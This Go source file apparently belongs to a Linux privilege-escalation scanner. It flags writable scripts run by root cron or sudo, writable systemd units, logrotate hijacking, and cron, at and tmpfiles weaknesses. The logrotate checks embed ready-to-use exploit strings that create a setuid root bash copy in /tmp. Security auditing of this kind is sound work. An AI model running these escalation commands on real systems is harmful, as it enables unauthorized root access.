package core

import (
	"fmt"
	"path/filepath"
	"strings"

	"talaria/models"
)

// ── CHAIN 1: Writable script/binary vs. scheduled execution ──────────────
type WritableScheduledChain struct{}

func (c *WritableScheduledChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, w := range report.Writeable {
		if w.IsExecutable || strings.HasSuffix(w.Path, ".sh") || strings.HasSuffix(w.Path, ".py") ||
			strings.HasSuffix(w.Path, ".pl") || strings.HasSuffix(w.Path, ".rb") {

			// 1a. Writable file executed by a root CronJob
			for _, cron := range report.CronJobs {
				if cron.IsRootJob && resolveCommandPath(cron.Command, w.Path) {
					results = append(results, ChainResult{
						Name:        fmt.Sprintf("Writable '%s' executed by root CronJob", w.Path),
						Description: fmt.Sprintf("Command: %s", cron.Command),
						RiskLevel:   "100% CONFIRMED",
						TargetPath:  w.Path,
					})
				}
			}

			// 1b. Writable file runnable via Sudo
			for _, sudo := range report.SudoPrivileges {
				if resolveCommandPath(sudo.Command, w.Path) {
					results = append(results, ChainResult{
						Name:        fmt.Sprintf("Writable '%s' can be run via Sudo", w.Path),
						Description: fmt.Sprintf("Command: %s", sudo.Command),
						RiskLevel:   "100% CONFIRMED",
						TargetPath:  w.Path,
					})
				}
			}

			// 1c. Writable Systemd unit file
			for _, sysd := range report.SystemdTimers {
				if sysd.Path == w.Path {
					results = append(results, ChainResult{
						Name:        fmt.Sprintf("Writable systemd unit: %s", w.Path),
						RiskLevel:   "100% CONFIRMED",
						Description: "Will be executed with root privileges on next timer trigger.",
						TargetPath:  w.Path,
					})
				}
			}
		}
	}
	return results
}

// ── CHAIN 17: Logrotate Configuration & Postrotate Script Hijack (E1) ─────────
// Checks for logrotate privilege escalation vectors:
// Two distinct sub-cases:
//  1. The logrotate config file itself is writable — attacker can inject any
//     postrotate command that runs as root the next time logrotate runs.
//  2. The config is not writable but references a postrotate script that IS
//     writable — attacker modifies the script, same outcome.
type LogrotateRootChain struct{}

func (c *LogrotateRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, lr := range report.Logrotate {
		if lr.IsWritable {
			// Case 1: the config itself is writable
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Writable logrotate config '%s' → root code execution", lr.ConfigPath),
				RiskLevel:   "100% CONFIRMED",
				Description: fmt.Sprintf("Logrotate config %s is writable. Injecting a postrotate block causes arbitrary commands to execute as root on the next log rotation (typically daily via cron/systemd timer).", lr.ConfigPath),
				Exploit: fmt.Sprintf(
					"echo -e 'postrotate\n\tcp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash\nendscript' >> %s  # wait for logrotate to run → /tmp/rootbash -p",
					lr.ConfigPath,
				),
				TargetPath: lr.ConfigPath,
			})
		} else {
			// Case 2: a referenced postrotate script is writable
			for _, script := range lr.PostrotatePaths {
				results = append(results, ChainResult{
					Name:        fmt.Sprintf("Writable postrotate script '%s' → root code execution", script),
					RiskLevel:   "100% CONFIRMED",
					Description: fmt.Sprintf("Logrotate config '%s' calls postrotate script '%s' which is writable. Modifying the script causes it to execute as root during the next log rotation.", lr.ConfigPath, script),
					Exploit:     fmt.Sprintf("echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> %s  # wait for logrotate → /tmp/rootbash -p", script),
					TargetPath:  script,
				})
			}
		}
	}
	return results
}

// ── CHAIN 28: Cron / Task Directory Permission Drift → Root Execution ────
type CronDirRootChain struct{}

func (c *CronDirRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, cd := range report.CronDirResults {
		if !cd.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Cron directory permission drift in '%s'", cd.Path),
			RiskLevel:   cd.RiskLevel,
			Description: fmt.Sprintf("%s. Allows creation of arbitrary crontabs or systemd units executed by root.", cd.Reason),
			Exploit:     cd.ExploitHint,
			TargetPath:  cd.Path,
		})
	}
	return results
}

// ── CHAIN 40: at Daemon Job Injection ───────────────────────
type AtJobRootChain struct{}

func (c *AtJobRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, at := range report.AtJobs {
		risk := "100% CONFIRMED"
		if !at.IsDangerous {
			risk = "POTENTIAL"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("at Daemon Scheduled Job Injection: %s", filepath.Base(at.Path)),
			RiskLevel:   risk,
			Description: at.Reason,
			Exploit:     at.ExploitHint,
			TargetPath:  at.Path,
			TriggerType: "⏰ SCHEDULED",
			MitreID:     "T1053.002",
		})
	}
	return results
}

// ── CHAIN 51: systemd-tmpfiles drop-in or directive hijacking ──────────────
type TmpfilesDropinChain struct{}

func (c *TmpfilesDropinChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, tf := range report.TmpfilesD {
		if !tf.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("systemd-tmpfiles Privilege Escalation (%s)", tf.Type),
			Description: tf.Reason,
			RiskLevel:   tf.RiskLevel,
			Exploit:     tf.ExploitHint,
			TargetPath:  tf.Path,
			TriggerType: "⏰ SCHEDULED",
			MitreID:     "T1543.002",
		})
	}
	return results
}
